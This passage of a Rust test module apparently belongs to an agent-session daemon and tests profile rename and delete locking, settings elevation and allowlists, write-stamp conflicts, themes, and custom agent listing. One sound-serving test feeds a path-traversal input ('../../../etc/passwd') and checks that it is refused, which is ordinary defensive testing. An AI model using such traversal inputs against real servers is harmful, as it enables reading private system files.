            "an unrelated reader is stalled"
        );
        drop(Transaction::try_acquire()?);
        assert!(source.is_dir());
        assert!(!source.with_file_name("renamed").exists());

        let original = source.with_file_name("original");
        std::fs::rename(&source, &original)?;
        std::fs::create_dir(&source)?;
        let marker = source.join("replacement");
        std::fs::write(&marker, "keep")?;
        drop(retention);

        let response = tokio::time::timeout(Duration::from_secs(3), rename).await?;
        assert_eq!(
            response.headers()[crate::daemon::ERROR_CODE_HEADER],
            "stale_target"
        );
        assert!(original.is_dir());
        assert_eq!(std::fs::read_to_string(marker)?, "keep");
        assert!(!source.with_file_name("renamed").exists());
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn catalogue_rename_distinguishes_busy_and_unavailable_transaction() -> anyhow::Result<()>
    {
        use crate::daemon::lifecycle::Transaction;
        use std::os::unix::fs::PermissionsExt;
        use std::time::Duration;

        let _home = crate::session::test_support::isolate_app_dir();
        let source = crate::session::get_profile_dir_path("source")?;
        std::fs::create_dir_all(&source)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let host = Transaction::try_acquire()?;
        let reader = state.profile_namespace.read().await;
        let bound = state.bind_profile_for_retirement("source".into()).await?;
        let rename = commit_bound_profile(state.clone(), rename_source_profile(), Some(bound));
        tokio::pin!(rename);
        assert!(futures_util::poll!(&mut rename).is_pending());
        assert!(
            state.profile_namespace.try_read().is_err(),
            "rename did not queue"
        );
        drop(reader);
        let busy = tokio::time::timeout(Duration::from_secs(3), rename).await?;
        assert_eq!(busy.status(), StatusCode::CONFLICT);
        assert_eq!(
            busy.headers()[crate::daemon::ERROR_CODE_HEADER],
            crate::daemon::ApiErrorCode::LifecycleLocked.as_str(),
        );
        assert!(source.is_dir());
        assert!(!source.with_file_name("renamed").exists());
        drop(host);

        let lock =
            crate::daemon::host_transport::local_socket_path()?.with_file_name("transaction.lock");
        std::fs::set_permissions(lock, std::fs::Permissions::from_mode(0o644))?;
        let unavailable = commit_profile_owned(state, rename_source_profile()).await;
        assert_eq!(unavailable.status(), StatusCode::SERVICE_UNAVAILABLE);
        assert!(!unavailable
            .headers()
            .contains_key(crate::daemon::ERROR_CODE_HEADER));
        assert!(source.is_dir());
        assert!(!source.with_file_name("renamed").exists());
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn cancelled_catalogue_waiter_cannot_abandon_rename_adoption() -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let storage = crate::session::Storage::new_unwatched("source")?;
        let mut row = crate::session::Instance::new("rename producer", "/tmp");
        row.source_profile = "source".into();
        row.view = crate::session::View::Structured;
        let id = row.id.clone();
        storage.update(|rows, _| {
            rows.push(row.clone());
            Ok(())
        })?;
        let state = crate::server::test_support::build_test_app_state(vec![row]);
        let served_profile = state.served_profile().to_string();
        state.rename_served_profile(&served_profile, "source");
        assert_eq!(&*state.served_profile(), "source");
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let epoch = state
            .mutation_epoch
            .load(std::sync::atomic::Ordering::SeqCst);
        let (entered, committed) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *PROFILE_COMMIT_PAUSE.lock().unwrap() = Some(ProfileCommitPause {
            profile: "source".into(),
            entered,
            resume: paused,
        });
        let mut requester = tokio::spawn(commit_profile(
            state.clone(),
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        ));
        reach_checkpoint(
            &PROFILE_COMMIT_PAUSE,
            committed,
            &mut requester,
            "the rename",
        )
        .await;
        assert!(root.join("profiles/renamed").is_dir());
        assert!(!root.join("profiles/source").exists());
        requester.abort();
        assert!(requester.await.unwrap_err().is_cancelled());
        let enqueue = state.session_service.enqueue_prompt(
            &id,
            "after-rename".into(),
            "accepted".into(),
            vec![],
            None,
            crate::server::session_service::QueueSender::default(),
        );
        tokio::pin!(enqueue);
        assert!(futures_util::poll!(&mut enqueue).is_pending());
        state.shutdown.cancel();
        resume.send(())?;
        assert_eq!(enqueue.await.unwrap().seq, 0);
        assert_eq!(&*state.served_profile(), "renamed");
        assert!(
            state
                .mutation_epoch
                .load(std::sync::atomic::Ordering::SeqCst)
                > epoch
        );
        assert!(
            !root.join("profiles/source").exists(),
            "queue must not recreate the old catalogue"
        );
        let rows = crate::session::Storage::open_unwatched("renamed")?.load()?;
        assert_eq!(rows[0].queued_prompts[0].id, "after-rename");
        assert_eq!(state.instances.read().await[0].source_profile, "renamed");
        state.runtime.work.drain().await;
        Ok(())
    }

    /// End to end through the handler with login on: without a recent
    /// passphrase a machine-wide leaf is refused, a plain profile leaf saves,
    /// and a save mixing both writes neither.
    #[tokio::test]
    #[serial_test::serial]
    async fn settings_save_elevates_only_machine_wide_leaves() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state =
            crate::server::test_support::build_test_app_state_configured(Vec::new(), |state| {
                state.login_manager = Arc::new(crate::server::login::LoginManager::new(Some("pw")));
            });
        let session = state
            .login_manager
            .create_session(b"bind", "127.0.0.1", "t")
            .await;
        let save = |body: serde_json::Value| {
            let state = state.clone();
            let session = session.clone();
            async move {
                update_settings(
                    State(state),
                    axum::extract::Query(SettingsQuery {
                        profile: None,
                        layer: None,
                    }),
                    HeaderMap::new(),
                    Some(axum::Extension(AuthenticatedBrowserSession(session))),
                    None,
                    Ok(Json(body)),
                )
                .await
                .into_response()
                .status()
            }
        };
        let machine_tool = || crate::session::Config::load().unwrap().session.default_tool;
        let profile_tool = || {
            let config = crate::session::load_profile_config("test").unwrap();
            serde_json::to_value(config).unwrap()["session"]["default_tool"]
                .as_str()
                .map(str::to_owned)
        };

        let mixed = json!({"session": {"default_tool": "codex", "sidebar_position": "right"}});
        assert_eq!(save(mixed).await, StatusCode::FORBIDDEN);
        assert_eq!(profile_tool(), None, "a refused save writes neither layer");
        let machine = json!({"session": {"sidebar_position": "right"}});
        assert_eq!(save(machine.clone()).await, StatusCode::FORBIDDEN);

        let profile = json!({"session": {"default_tool": "codex"}});
        assert_eq!(save(profile).await, StatusCode::OK);
        assert_eq!(profile_tool().as_deref(), Some("codex"));
        assert_eq!(machine_tool(), None);

        state.login_manager.elevate_session(&session).await;
        assert_eq!(save(machine).await, StatusCode::OK);
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn retained_purge_owner_refuses_profile_mutation_without_degrading_health(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let storage = crate::session::Storage::new_unwatched("source")?;
        crate::session::Storage::new_unwatched("keep")?;
        let mut row = crate::session::Instance::new("retained owner", "/tmp");
        row.source_profile = "source".into();
        row.terminal_scopes = Some(vec![]);
        let owner = crate::session::purge_owners::PurgeOwner::record(
            &storage,
            &row,
            crate::session::purge_owners::PurgeCapture::new(&row)?,
        )?;
        let state = crate::server::test_support::build_test_app_state(vec![]);
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        for mutation in [
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
            crate::daemon::ProfileMutation::Delete {
                name: "source".into(),
                query: crate::daemon::DeleteProfileQuery {
                    replacement_default: Some("keep".into()),
                },
            },
        ] {
            let response = commit_profile(state.clone(), mutation).await;
            assert_eq!(response.status(), StatusCode::CONFLICT);
            assert_eq!(
                response.headers()[crate::daemon::ERROR_CODE_HEADER],
                "lifecycle_locked"
            );
            let body: serde_json::Value =
                serde_json::from_slice(&to_bytes(response.into_body(), 65536).await?)?;
            assert_eq!(body["error"], "pending_purge");
            assert_eq!(
                *state.canonical_health.read().await,
                crate::daemon::RuntimeHealth::Healthy
            );
            assert!(root.join("profiles/source").is_dir());
            assert!(!root.join("profiles/renamed").exists());
        }
        owner.release()?;
        let response = commit_profile(
            state,
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK);
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn profile_catalogue_mutations_publish_before_receipt() -> anyhow::Result<()> {
        use axum::{
            body::Body,
            http::Request,
            routing::{delete, get, patch},
            Router,
        };
        use tower::ServiceExt;

        let temp = tempfile::tempdir()?;
        let _guard = crate::session::test_support::isolate_app_dir_at(temp.path());
        crate::session::purge_owners::initialize(&crate::session::get_app_dir()?)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::session::Storage::new("alpha", state.file_watch.clone())?;
        crate::session::save_profile_config(
            "alpha",
            &crate::session::ProfileConfig {
                description: Some("retained catalogue description".into()),
                ..Default::default()
            },
        )?;
        crate::session::set_default_profile("alpha")?;

        *state.canonical_metadata.write().await =
            crate::server::reload::load_all_profiles(&state.file_watch)?.metadata;
        let mut revision = state.runtime.publish(&state).await?.value.cursor.revision;
        let router = Router::new()
            .route("/api/profiles", get(list_profiles).post(create_profile))
            .route("/api/profiles/{name}", delete(delete_profile))
            .route("/api/profiles/{name}/rename", patch(rename_profile))
            .route("/api/default-profile", patch(default_profile))
            .with_state(state.clone());

        for (method, uri, body, status, expected_default, expected_names) in [
            (
                "POST",
                "/api/profiles",
                r#"{"name":"beta"}"#,
                StatusCode::CREATED,
                "alpha",
                &["alpha", "beta"][..],
            ),
            (
                "PATCH",
                "/api/default-profile",
                r#"{"name":"beta"}"#,
                StatusCode::OK,
                "beta",
                &["alpha", "beta"][..],
            ),
            (
                "PATCH",
                "/api/profiles/beta/rename",
                r#"{"new_name":"gamma"}"#,
                StatusCode::OK,
                "gamma",
                &["alpha", "gamma"][..],
            ),
            (
                "DELETE",
                "/api/profiles/gamma?replacement_default=alpha",
                "",
                StatusCode::OK,
                "alpha",
                &["alpha"][..],
            ),
            (
                "POST",
                "/api/profiles",
                r#"{"name":"gamma"}"#,
                StatusCode::CREATED,
                "alpha",
                &["alpha", "gamma"][..],
            ),
        ] {
            if method == "DELETE" {
                for replacement in ["gamma", "missing"] {
                    let response = router
                        .clone()
                        .oneshot(
                            Request::builder()
                                .method("DELETE")
                                .uri(format!(
                                    "/api/profiles/gamma?replacement_default={replacement}"
                                ))
                                .body(Body::empty())?,
                        )
                        .await?;
                    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
                    assert!(crate::session::get_profile_dir_path("gamma")?.is_dir());
                    assert_eq!(crate::session::Config::load()?.default_profile, "gamma");
                }
            }
            let response = router
                .clone()
                .oneshot(
                    Request::builder()
                        .method(method)
                        .uri(uri)
                        .header("content-type", "application/json")
                        .body(Body::from(body))?,
                )
                .await?;
            assert_eq!(response.status(), status);
            let receipt = response
                .headers()
                .get(crate::daemon::RUNTIME_REVISION_HEADER)
                .expect("a successful profile mutation must acknowledge its published snapshot")
                .to_str()?
                .parse::<u64>()?;
            assert!(receipt > revision);
            revision = receipt;
            let snapshot = state.runtime.snapshot(&state).await?;
            assert_eq!(snapshot.value.cursor.revision, receipt);
            assert_eq!(snapshot.value.contents.default_profile, expected_default);
            assert_eq!(
                snapshot
                    .value
                    .contents
                    .profiles
                    .iter()
                    .map(|profile| profile.name.as_str())
                    .collect::<Vec<_>>(),
                expected_names
            );

            let response = router
                .clone()
                .oneshot(
                    Request::builder()
                        .uri("/api/profiles")
                        .body(Body::empty())?,
                )
                .await?;
            assert_eq!(response.status(), StatusCode::OK);
            let profiles: Vec<serde_json::Value> =
                serde_json::from_slice(&to_bytes(response.into_body(), usize::MAX).await?)?;
            assert_eq!(
                profiles
                    .iter()
                    .filter(|profile| profile["is_default"] == true)
                    .map(|profile| profile["name"].as_str().unwrap())
                    .collect::<Vec<_>>(),
                [expected_default]
            );
        }
        let served_profile = state.served_profile().to_string();
        state.rename_served_profile(&served_profile, "alpha");
        let response = router
            .clone()
            .oneshot(
                Request::builder()
                    .method("DELETE")
                    .uri("/api/profiles/alpha")
                    .body(Body::empty())?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::CONFLICT);
        assert!(crate::session::get_profile_dir_path("alpha")?.is_dir());
        assert_eq!(&*state.served_profile(), "alpha");
        assert_eq!(
            state.runtime.snapshot(&state).await?.value.cursor.revision,
            revision
        );
        std::fs::write(
            crate::session::get_profile_dir_path("alpha")?.join("config.toml"),
            "description = [",
        )?;
        let response = router
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/profiles")
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"name":"not-committed"}"#))?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::SERVICE_UNAVAILABLE);
        assert!(!crate::session::get_profile_dir_path("not-committed")?.exists());
        let snapshot = state.runtime.publish(&state).await?;
        assert!(
            matches!(&snapshot.value.contents.health, crate::daemon::RuntimeHealth::Degraded {
            code: crate::daemon::ReloadFailureCode::ProfileData, profiles
        } if profiles == &["alpha"])
        );
        let response = router
            .oneshot(
                Request::builder()
                    .uri("/api/profiles")
                    .body(Body::empty())?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::OK);
        let profiles: Vec<serde_json::Value> =
            serde_json::from_slice(&to_bytes(response.into_body(), usize::MAX).await?)?;
        assert_eq!(profiles[0]["description"], "retained catalogue description");
        Ok(())
    }

    #[test]
    fn cityhall_profile_leaf_allows_only_the_curated_trash_cluster() {
        // Every curated leaf, on its own and bundled, is permitted.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({
                "session": {
                    "delete_to_trash": true,
                    "confirm_delete": false,
                    "trash_retention_minutes": 43200
                }
            })),
            None
        );
        // An empty patch is a no-op, not a violation.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({"session": {}})),
            None
        );
        // Any leaf outside the allowlist is reported by its dotted path.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({
                "session": {"delete_to_trash": true, "yolo_mode": true}
            })),
            Some("session.yolo_mode".to_string())
        );
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({"theme": {"name": "x"}})),
            Some("theme.name".to_string())
        );
    }

    fn custom_agents(entries: &[(&str, &str)]) -> HashMap<String, String> {
        entries
            .iter()
            .map(|(name, command)| ((*name).to_string(), (*command).to_string()))
            .collect()
    }

    /// The default policy, for the tests that predate the allowlist and care
    /// about other fields.
    fn unrestricted() -> crate::acp::agent_policy::AgentPolicy {
        crate::acp::agent_policy::AgentPolicy::for_test(false, &[])
    }

    /// #3241: policy is a separate axis from capability. A disallowed agent must
    /// still report `acp_capable: true` so the settings surfaces that enumerate
    /// this endpoint can keep editing its per-agent structured-view defaults;
    /// only `acp_allowed` goes false. Overloading `acp_capable` would have hidden
    /// it from the operator's own settings UI.
    #[test]
    fn acp_allowed_is_independent_of_acp_capable() {
        let custom = custom_agents(&[("oc-sp", "ocp run sp"), ("blocked", "ssh host claude")]);
        let acp = custom_agents(&[
            ("oc-sp", "ocp run sp acp"),
            ("blocked", "ocp run blocked acp"),
        ]);
        let policy = crate::acp::agent_policy::AgentPolicy::for_test(true, &["oc-sp"]);
        let entries = build_custom_agent_infos(&custom, &acp, &HashMap::new(), &policy);

        let oc_sp = entries.iter().find(|e| e.name == "oc-sp").unwrap();
        assert!(oc_sp.acp_capable && oc_sp.acp_allowed);

        let blocked = entries.iter().find(|e| e.name == "blocked").unwrap();
        assert!(
            blocked.acp_capable,
            "capability is intrinsic and policy must not erase it"
        );
        assert!(!blocked.acp_allowed, "policy denies this agent");

        // Unrestricted leaves both true, so the default path is unchanged.
        let entries = build_custom_agent_infos(&custom, &acp, &HashMap::new(), &unrestricted());
        assert!(entries.iter().all(|e| e.acp_capable && e.acp_allowed));
    }

    #[test]
    fn custom_agent_entries_never_serialize_command_values() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[("remote-agent", "ssh -t prod.example claude")]),
            &HashMap::new(),
            &HashMap::new(),
            &unrestricted(),
        );

        let json = serde_json::to_string(&entries).unwrap();
        assert!(json.contains("remote-agent"));
        assert!(!json.contains("ssh"));
        assert!(!json.contains("prod.example"));
        assert!(!json.contains("claude"));
    }

    #[test]
    fn serialized_custom_agent_response_contains_no_command_or_detect_as_data() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[("remote-agent", "ssh -t prod.example claude")]),
            &HashMap::new(),
            &HashMap::new(),
            &unrestricted(),
        );
        let value = serde_json::to_value(&entries).unwrap();

        assert_eq!(value[0]["kind"], "custom");
        assert_eq!(value[0]["name"], "remote-agent");
        assert_eq!(value[0]["binary"], "remote-agent");
        assert_eq!(value[0]["installed"], true);
        assert_eq!(value[0]["host_only"], false);
        assert_eq!(value[0]["install_hint"], "Configured custom agent");

        let serialized = value.to_string();
        assert!(!serialized.contains("ssh -t prod.example claude"));
        assert!(!serialized.contains("prod.example"));
        assert!(!serialized.contains("agent_detect_as"));
    }

    #[test]
    fn a_custom_agent_is_always_yolo_only_in_the_views_that_run_an_always_yolo_base() {
        let custom = custom_agents(&[
            ("my-pi", "pi --profile work"),
            ("own-pi", "pi"),
            ("my-claude", "claude"),
        ]);
        let detect_as =
            custom_agents(&[("my-pi", "pi"), ("own-pi", "pi"), ("my-claude", "claude")]);
        let acp = custom_agents(&[("own-pi", "own-pi-acp")]);
        let entries = build_custom_agent_infos(&custom, &acp, &detect_as, &unrestricted());
        // (terminal, structured): a terminal session runs the base CLI, a structured one its adapter.
        for (name, expected) in [
            ("my-pi", (true, true)),
            ("own-pi", (true, false)),
            ("my-claude", (false, false)),
        ] {
            let entry = entries.iter().find(|e| e.name == name).unwrap();
            assert_eq!(
                (entry.always_yolo, entry.acp_always_yolo),
                expected,
                "{name}"
            );
        }
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn agents_resolve_the_requested_profile() {
        let _home = crate::session::test_support::isolate_app_dir();
        for (profile, base) in [("alpha", "pi"), ("beta", "claude")] {
            crate::session::create_profile(profile).unwrap();
            std::fs::write(
                crate::session::config::profile_config::get_profile_config_path(profile).unwrap(),
                format!(
                    "[session.custom_agents]\nwrapper = \"{base}\"\nrelay = \"work-relay\"\n\n[session.agent_detect_as]\nwrapper = \"{base}\"\n"
                ),
            )
            .unwrap();
        }
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        for (profile, always_yolo, routed) in [("alpha", true, false), ("beta", false, true)] {
            let query = AgentsQuery {
                profile: Some(profile.into()),
                ..Default::default()
            };
            let Ok(Json(agents)) =
                list_agents(State(state.clone()), axum::extract::Query(query)).await
            else {
                panic!("{profile}: list_agents failed");
            };
            let wrapper = agents.iter().find(|a| a.name == "wrapper").unwrap();
            assert_eq!(wrapper.always_yolo, always_yolo, "{profile}");
            assert_eq!(!wrapper.providers.is_empty(), routed, "{profile}");
        }
        // A repository alias routes alpha's relay, which runs no known binary, in the list
        // as in a switch's check.
        let repo = tempfile::tempdir().unwrap();
        std::fs::create_dir(repo.path().join(".agent-of-empires")).unwrap();
        std::fs::write(
            repo.path().join(".agent-of-empires/config.toml"),
            "[session.agent_detect_as]\nrelay = \"claude\"\n",
        )
        .unwrap();
        let query = AgentsQuery {
            profile: Some("alpha".into()),
            path: Some(repo.path().to_string_lossy().into_owned()),
            ..Default::default()
        };
        let Ok(Json(agents)) = list_agents(State(state.clone()), axum::extract::Query(query)).await
        else {
            panic!("alpha with a repository: list_agents failed");
        };
        let listed: Vec<String> = agents
            .iter()
            .find(|a| a.name == "relay")
            .unwrap()
            .providers
            .iter()
            .map(|p| p.id.clone())
            .collect();
        let claude: Vec<String> = crate::plugin::agent_integration::agent_providers("claude")
            .into_iter()
            .map(|p| p.id)
            .collect();
        assert!(!listed.is_empty());
        assert_eq!(listed, claude);
        let unknown = AgentsQuery {
            profile: Some("gone".into()),
            ..Default::default()
        };
        let Err(response) = list_agents(State(state), axum::extract::Query(unknown)).await else {
            panic!("an unknown profile must not list agents");
        };
        assert_eq!(response.status(), StatusCode::NOT_FOUND);
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn agents_list_a_missing_featured_agent_and_one_selectable_default() {
        let _home = crate::session::test_support::isolate_app_dir();
        let dir = tempfile::tempdir().unwrap();
        let index = dir.path().join("featured.toml");
        std::fs::write(
            &index,
            "[plugins.\"acme.zzmissing\"]\nsource = \"gh:acme/zzmissing\"\nversions = {}\nprovides_agents = [\"zzmissing\"]\n",
        )
        .unwrap();
        let _featured =
            crate::session::test_support::EnvGuard::set(&[("AOE_FEATURED_INDEX_PATH", &index)]);
        crate::session::config::update_config(|config| {
            config
                .session
                .custom_agents
                .insert("wrapper".into(), "pi".into());
            config.session.default_tool = Some("wrapper".into());
        })
        .unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let Ok(Json(agents)) = list_agents(State(state), Default::default()).await else {
            panic!("list_agents failed");
        };
        let missing: Vec<_> = agents.iter().filter(|a| a.name == "zzmissing").collect();
        assert_eq!(missing.len(), 1);
        assert!(missing[0].unavailable.is_some() && !missing[0].default);
        let defaults: Vec<_> = agents.iter().filter(|a| a.default).collect();
        assert_eq!(defaults.len(), 1);
        assert_eq!(defaults[0].name, "wrapper");
        assert!(defaults[0].unavailable.is_none());
    }

    #[tokio::test]
    async fn serve_sound_serves_events_and_refuses_anything_else() {
        let resp = serve_sound(axum::extract::Path("idle".to_string())).await;
        assert_eq!(resp.status(), StatusCode::OK);
        let body = to_bytes(resp.into_body(), 1 << 20).await.unwrap();
        assert_eq!(&body[..], crate::sound::SoundEvent::Idle.wav());

        for name in ["idle.wav", "../../../etc/passwd", "IDLE "] {
            let resp = serve_sound(axum::extract::Path(name.to_string())).await;
            assert_eq!(resp.status(), StatusCode::NOT_FOUND, "{name}");
            let body = to_bytes(resp.into_body(), 1024).await.unwrap();
            assert!(body.is_empty(), "{name}: unexpected body bytes");
        }
    }
    /// A PATCH whose connection dropped can commit after the client's newer edit of the
    /// same leaf; the stamp makes the server drop it instead of restoring the old value.
    #[tokio::test]
    #[serial_test::serial]
    async fn settings_save_drops_a_late_older_write_of_the_same_leaf() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let save = |tab_seq: &'static str, body: serde_json::Value| {
            let state = state.clone();
            async move {
                let mut headers = HeaderMap::new();
                headers.insert(WRITE_STAMP_HEADER, tab_seq.parse().unwrap());
                update_settings(
                    State(state),
                    axum::extract::Query(SettingsQuery {
                        profile: None,
                        layer: Some("machine".into()),
                    }),
                    headers,
                    None,
                    None,
                    Ok(Json(body)),
                )
                .await
                .into_response()
                .status()
            }
        };

        let slice = |slice: &str| json!({"systemd": {"slice": slice}});
        assert_eq!(save("tab1.2", slice("newer.slice")).await, StatusCode::OK);
        assert_eq!(
            save("tab1.1", slice("older.slice")).await,
            StatusCode::CONFLICT
        );
        assert_eq!(
            crate::session::Config::load().unwrap().systemd.slice,
            "newer.slice"
        );
        // Another tab has its own sequence, and an unstamped write is never dropped.
        assert_eq!(
            save("tab2.1", slice("other-tab.slice")).await,
            StatusCode::OK
        );
        assert_eq!(
            update_settings(
                State(state.clone()),
                axum::extract::Query(SettingsQuery {
                    profile: None,
                    layer: Some("machine".into()),
                }),
                HeaderMap::new(),
                None,
                None,
                Ok(Json(json!({"systemd": {"slice": "unstamped.slice"}}))),
            )
            .await
            .into_response()
            .status(),
            StatusCode::OK
        );

        // Consent has its own writer, and still records the stamp it applied.
        let consent = |enabled: bool| json!({"telemetry": {"enabled": enabled}});
        assert_eq!(save("tab3.2", consent(true)).await, StatusCode::OK);
        assert_eq!(save("tab3.1", consent(false)).await, StatusCode::CONFLICT);
        assert!(crate::session::get_telemetry_settings().enabled);
        crate::telemetry::consent::set_consent(false).unwrap();
    }

    /// #7274: two windows that switch plugins without reading in between keep each other's switch.
    #[tokio::test]
    #[serial_test::serial]
    async fn muting_a_plugin_keeps_the_mutes_other_windows_saved() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let (ok, bad) = (StatusCode::OK, StatusCode::BAD_REQUEST);
        for (value, status, muted) in [
            (json!({"add": ["a.x"], "remove": []}), ok, vec!["a.x"]),
            (json!({"add": ["b.y"]}), ok, vec!["a.x", "b.y"]),
            (json!({"add": ["b.y"]}), ok, vec!["a.x", "b.y"]),
            (json!({"remove": ["a.x"]}), ok, vec!["b.y"]),
            (json!({"add": ["a.x"], "toggle": []}), bad, vec!["b.y"]),
            (json!({"add": [1]}), bad, vec!["b.y"]),
            (json!([1]), bad, vec!["b.y"]),
            (json!(["c.z"]), ok, vec!["c.z"]),
        ] {
            let response = update_settings(
                State(state.clone()),
                axum::extract::Query(SettingsQuery {
                    profile: None,
                    layer: Some("machine".into()),
                }),
                HeaderMap::new(),
                None,
                None,
                Ok(Json(json!({"web": {"notify_muted_plugins": value}}))),
            )
            .await
            .into_response();
            assert_eq!(response.status(), status, "{value}");
            let saved = crate::session::Config::load().unwrap().web;
            assert_eq!(saved.notify_muted_plugins, muted, "{value}");
        }
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn theme_save_drops_a_late_older_write_of_the_same_leaf() {
        use crate::session::config::ColorMode;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let save = |tab_seq: &'static str, name: Option<String>, mode: Option<ColorMode>| {
            let state = state.clone();
            async move {
                let mut headers = HeaderMap::new();
                headers.insert(WRITE_STAMP_HEADER, tab_seq.parse().unwrap());
                update_theme(
                    State(state),
                    headers,
                    Ok(Json(ThemePatch {
                        name,
                        web_name: None,
                        color_mode: mode,
                    })),
                )
                .await
                .into_response()
                .status()
            }
        };

        assert_eq!(
            save("tab1.2", None, Some(ColorMode::Palette)).await,
            StatusCode::OK
        );
        assert_eq!(
            save("tab1.1", None, Some(ColorMode::Truecolor)).await,
            StatusCode::CONFLICT
        );
        assert_eq!(
            crate::session::Config::load().unwrap().theme.color_mode,
            ColorMode::Palette
        );

        // A fresh name still lands when its stale color mode is dropped from the same patch.
        let name = crate::theme::available_themes().remove(0);
        assert_eq!(
            save("tab1.1", Some(name.clone()), Some(ColorMode::Truecolor)).await,
            StatusCode::OK
        );
        let theme = crate::session::Config::load().unwrap().theme;
        assert_eq!(theme.name, name);
        assert_eq!(theme.color_mode, ColorMode::Palette);
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn a_web_theme_paints_the_dashboard_and_leaves_the_terminal_app_alone() {
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        // (PATCH body, the dashboard's theme after it, the terminal app's)
        for (body, web, terminal) in [
            (serde_json::json!({"name": "dracula"}), "dracula", "dracula"),
            (serde_json::json!({"web_name": "light"}), "light", "dracula"),
            (serde_json::json!({"name": "empire"}), "light", "empire"),
            (serde_json::json!({"web_name": ""}), "empire", "empire"),
        ] {
            let patch = serde_json::from_value(body.clone()).unwrap();
            let saved = update_theme(State(state.clone()), HeaderMap::new(), Ok(Json(patch)))
                .await
                .into_response();
            assert_eq!(saved.status(), StatusCode::OK, "{body}");
            let Json(painted) = get_current_theme(State(state.clone())).await;
            assert_eq!(painted.name, web, "{body}");
            assert_eq!(
                crate::session::config::resolve_theme_name(),
                terminal,
                "{body}"
            );
        }
    }

    async fn put_default_model(
        state: &Arc<AppState>,
        profile: &str,
        agent: &str,
        model: &str,
    ) -> (StatusCode, Option<String>, serde_json::Value) {
        let resp = set_agent_default_model(
            State(state.clone()),
            axum::extract::Path((profile.to_string(), agent.to_string())),
            Ok(Json(AgentDefaultModelBody {
                model: model.to_string(),
            })),
        )
        .await;
        let status = resp.status();
        let code = resp
            .headers()
            .get(crate::daemon::ERROR_CODE_HEADER)
            .map(|v| v.to_str().unwrap().to_string());
        let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
        (status, code, serde_json::from_slice(&body).unwrap())
    }

    async fn get_default_model(profile: &str, agent: &str) -> serde_json::Value {
        let resp = get_agent_default_model(axum::extract::Path((
            profile.to_string(),
            agent.to_string(),
        )))
        .await;
        assert_eq!(resp.status(), StatusCode::OK);
        let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
        serde_json::from_slice(&body).unwrap()
    }

    fn set_profile_acp_defaults(profile: &str, defaults: serde_json::Value) {
        crate::session::update_profile_config(profile, |p| {
            p.overrides.remove("acp");
            if defaults.as_object().is_some_and(|d| !d.is_empty()) {
                p.overrides.insert(
                    "acp".to_string(),
                    serde_json::json!({ "acp_defaults": defaults }),
                );
            }
            Ok(())
        })
        .unwrap();
    }

    fn set_machine_acp_defaults(defaults: serde_json::Value) {
        crate::session::update_config(|c| {
            c.acp.acp_defaults = serde_json::from_value(defaults).unwrap();
        })
        .unwrap();
    }

    fn profile_acp(profile: &str) -> serde_json::Value {
        let config = crate::session::load_profile_config(profile).unwrap();
        config.overrides.get("acp").cloned().unwrap_or_default()
    }

    /// The PUT changes only the Agent's `model`, in the key its reads resolve to, and copies
    /// nothing down from the machine layer.
    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_writes_only_that_model() {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        set_machine_acp_defaults(json!({"claude": {"effort": "high"}}));
